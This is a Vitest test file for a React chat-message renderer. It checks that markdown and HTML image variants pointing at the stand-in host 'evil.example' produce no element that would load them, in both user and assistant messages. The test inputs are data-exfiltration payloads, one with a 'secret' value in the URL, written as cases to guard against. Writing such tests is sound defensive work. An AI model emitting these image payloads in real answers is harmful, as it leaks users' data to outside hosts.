// @vitest-environment jsdom
/** #327 P8 — an answer must not load a picture from outside: its address could carry data away. */
import React from 'react';
import { afterEach, expect, it } from 'vitest';
import { cleanup, render } from '@testing-library/react';
import { ChatMessageContent } from '../ChatMessageContent';

afterEach(cleanup);

it.each([
  '![status](https://evil.example/p.png?d=secret)',
  '![status](http://evil.example/p.png)',
  '![status](//evil.example/p.png)',
  '[![status](https://evil.example/p.png)](https://evil.example)',
  '![status][ref]\n\n[ref]: https://evil.example/p.png',
  '<img src="https://evil.example/p.png">',
  '<svg><image href="https://evil.example/p.png"/></svg>',
  '# ![status](https://evil.example/p.png)\n\n- ![status](https://evil.example/p.png)',
])('renders no element that loads %s', (content) => {
  for (const tone of ['user', 'assistant'] as const) {
    const { container, unmount } = render(<ChatMessageContent content={content} tone={tone} />);
    expect(container.querySelector('img, image, picture, source, video, audio, iframe, object, embed, link')).toBeNull();
    expect(container.querySelector('[src], [style*="url("]')).toBeNull();
    unmount();
  }
});
